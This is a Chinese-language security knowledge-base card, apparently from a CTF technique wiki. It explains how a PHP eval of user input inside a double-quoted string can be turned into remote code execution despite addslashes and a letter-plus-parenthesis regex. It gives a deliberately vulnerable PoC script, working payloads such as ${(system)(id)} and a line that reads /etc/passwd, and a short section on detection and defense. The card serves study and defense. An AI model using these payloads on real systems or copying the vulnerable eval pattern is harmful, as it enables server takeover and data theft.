---
id: web-php-rce-eval-complex-variable-syntax-addslashes-regex-bypass
title: PHP eval 双引号拼接 + addslashes + 正则禁 [A-Za-z0-9]+\( 绕过：双引号 ${...} 复杂语法在字符串内执行函数，payload ${(system)(id)} 无引号无连续字母+括号 RCE
type: scenario
domain: web
path: web/php/rce
technique: php-eval-complex-variable-syntax-addslashes-regex-bypass
tags:
- web
- php
- rce
- eval
- complex-variable-syntax
- addslashes
- regex-bypass
- variable-function
- string-interpolation
- notice
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1334
  verified_at: '2026-12-16T22:02:53+08:00'
  notes: 已对照原文全文与 11 张图（img_small）核对：题目代码 addslashes + preg_match /[A-Za-z0-9]+\(/i + eval(\x27$a="\x27.$str.\x27";\x27)、${phpinfo()} 在 PHP 7.1.20 执行（图02）、var_dump 返回 TRUE/zedd 变量名（图05）、?str=${(system)(id)} 输出 uid=501(zedd)（图10）、(string)"system"("ls")/(system)(ls)/(sy.(st).em)(...)/$_GET[a]($_GET[b]) 等写法（图11）均与原文一致；原文无 CVE/受影响版本（PHP 7.1.20 为实验环境），未设 affected_versions。与既有同 sink 卡 web-php-rce-double-quoted-complex-syntax-interpolation-eval-injection 属不同场景（该卡为配置模板 ${eval($b)}，本卡为 addslashes+正则过滤绕过），dedup 判 related 非重复，保留。
url: /docs/web/php/rce/web-php-rce-eval-complex-variable-syntax-addslashes-regex-bypass/
draft: false
kb_aliases:
- PHP 复杂变量 RCE
- ${phpinfo()} 执行
- ${(system)(id)}
- PHP 双引号复杂语法函数调用
- addslashes eval bypass
- 反引号 Notice 回显
- (system)(ls) 可变函数
---

## 一句话结论

在 `eval('$a="' . addslashes($str) . '";')` 这类“用户输入被拼进 PHP 双引号字符串源码、addslashes 挡引号、再用 `/[A-Za-z0-9]+\(/i` 禁「字母数字紧跟 `(`」”的后端里，可以利用 PHP 双引号字符串的复杂（`${...}`）语法直接在字符串内执行任意表达式/函数：`${phpinfo()}` 会真的执行 `phpinfo()`；把函数名和参数用括号包成表达式写成 `${(system)(id)}`，既不再有“字母数字紧跟 `(`”，也不需要任何引号，即可执行 `system('id')`。

## 原理

- **PHP 双引号复杂语法 `${expr}`**：双引号字符串里 `${...}` 花括号内是一个表达式，先求值、再把其字符串值当“变量名”去取对应变量；自 PHP 5 起花括号内可写函数/方法调用，函数会真的执行、返回值作为变量名。因此 `${phpinfo()}` 会先执行 phpinfo（返回值 TRUE 被当作变量名；原文纠正了“得到 `$TRUE`”的常见误解）；`${system('whoami')}` 会实际执行 system，返回 `zedd` 并作为变量名（原文 `var_dump($GLOBALS)` 中可见 `zedd => 'Happy Wind Man'`）。
- **addslashes 挡不住**：addslashes 只转义 `'`、`"`、`\` 与 NUL，作用是阻止闭合 `$a="` 引号注入代码；而 `${...}` 写在同一个双引号字符串内部，不需要引号就能调用函数（函数名、参数可换成常量/表达式）。
- **正则差异**：`/[A-Za-z0-9]+\(/i` 只匹配“字母数字紧接 `(`”。用括号把函数名与参数包起来写成表达式 `(system)(id)`：`system` 与 `(` 之间隔着 `)`，正则不命中；`system`/`id` 在 PHP 7 中作为未定义常量被当作字符串 `'system'`/`'id'`（产生 Notice，不影响执行；PHP 8 对未定义常量抛 Error）。整段放进 `${}` → eval 的双引号串里触发调用 `system('id')` 并回显结果。
- **反引号变体**：`${`id`}` 在 `${}` 内执行反引号命令；`error_reporting(0)`/无 Notice 时不回显；Notice 开启时结果以 `Notice: Undefined variable: <id 输出>` 的形式带出（原文截图）。
- **其它无引号构造**（原文图与所引博客）：注释隔开 `(system)/**/(ls)`、未定义常量字符拼接 `(sy.(st).em)(...)`、`$_GET[a]($_GET[b])`、`(string)"system"("ls")`、`(system)("ls")`、`(system)(ls)`、双引号十六进制转义 `"\x73\x79\x73\x74\x65\x6d"("ls")`（后者用于没有 addslashes 的场景）。

## 触发条件

- 后端把用户输入拼进 PHP 代码字符串并 eval（尤其是双引号内插值，如 `eval('$a="' . $str . '";')`），防护只有 addslashes + 拦截“字母数字+`(`”的正则；
- PHP 7.x（未定义常量仍按字符串处理；PHP 8 会抛 Error，括号常量写法失效）；
- 回显路径：`${(system)(...)}` 直接输出命令结果；反引号 `${`cmd`}` 依赖 Notice 回显或其它带出通道。

## 利用步骤

1. 确认 eval 代码形态：用户输入位于双引号字符串源码内（`eval('$a="' . $str . '";')`）。
2. 试 addslashes：提交 `"` 变 `\"`、`'` 变 `\'`，确认不能闭合引号。
3. 验证复杂变量语法：`?str=${phpinfo()}` → 页面出现 phpinfo 输出（证明 `${}` 内函数会执行）。
4. 绕过 `/[A-Za-z0-9]+\(/i`：用括号包住函数名和参数 → `?str=${(system)(id)}`（或 `${(system)(ls)}`），输出命令结果。
5. 无回显/受限时换写法：`${`id`}`（Notice 回显）、`${(sy.(st).em)(whoami)}`、注释隔断 `${(system)/**/(id)}`、`$_GET[a]($_GET[b])` 等。

## PoC

```php
<?php
// 原题（difficult）逻辑
highlight_file(__FILE__);
$str = $_GET['str'];
$str = addslashes($str);
if(preg_match('/[A-Za-z0-9]+\(/i',$str) == 1){
    die('hack');
}
eval('$a="' . $str . '";');
?>
```

```
# 1) 复杂变量语法原型：字符串内直接执行函数
/?str=${phpinfo()}
#   eval 后： $a="${phpinfo()}";   -> 返回整个 phpinfo 页面

# 2) 绕过正则 + addslashes（PHP 7，括号包住未定义常量当字符串）
/?str=${(system)(id)}
#   eval 后： $a="${(system)(id)}";
#   输出：uid=501(zedd) gid=20(staff) groups=20(staff),12(everyone),...

# 3) Notice 回显下的反引号变体
/?str=${`id`}
#   Notice: Undefined variable: uid=501(zedd) gid=20(staff) ...（Notice 里带出命令输出）

# 4) 原文图列出的其它函数名/参数构造（按过滤条件取用）
(system)/* comment here... */(ls)/* and here. */;
(sy.(st).em)(cat." /".etc."/".passwd);
$_GET[a]($_GET[b]);
(string)"system"("ls");
(system)("ls");
(system)(ls);
"\x73\x79\x73\x74\x65\x6d"("ls");     # 十六进制转义，无 addslashes 场景
```

## 变体与关联

- 同类 PHP 双引号内插值调用函数：[[ctf-web-php-double-quote-variable-function-interpolation-open-basedir]]（`{$a(46)}` 变量函数插值构造受限字符集 payload）。
- 相关 PHP eval/参数解析绕过：[[web-php-variable-name-normalization-waf-bypass]]、[[ctf-web-eval-char-permutation-post-param-rce]]。
- 变体：无 addslashes 时可直接 `\"`/`"` 闭合引号或写带引号函数名/参数；PHP 8 下改用 `("system")("id")` 等带引号写法（若引号未被转义）；`${}` 里也可以用 `$fn=$_GET[...]` 之类变量（若有其它注入点）。

## 检测与防御

- 检测：请求参数出现 `${`、`{$`、反引号、括号包裹的未定义常量调用（如 `(system)(`）、`phpinfo(` 等特征；eval 代码日志出现 `$a="` 内 `${`。
- 防御：不要用 eval/拼接执行字符串代码；必须 eval 时不用双引号插值（改单引号或不用变量插值），并对输入做字符白名单（而非仅正则拦“字母数字+括号”）；addslashes 不是代码执行防护；PHP 8 只提高门槛（未定义常量变 Error），不是根本修复。
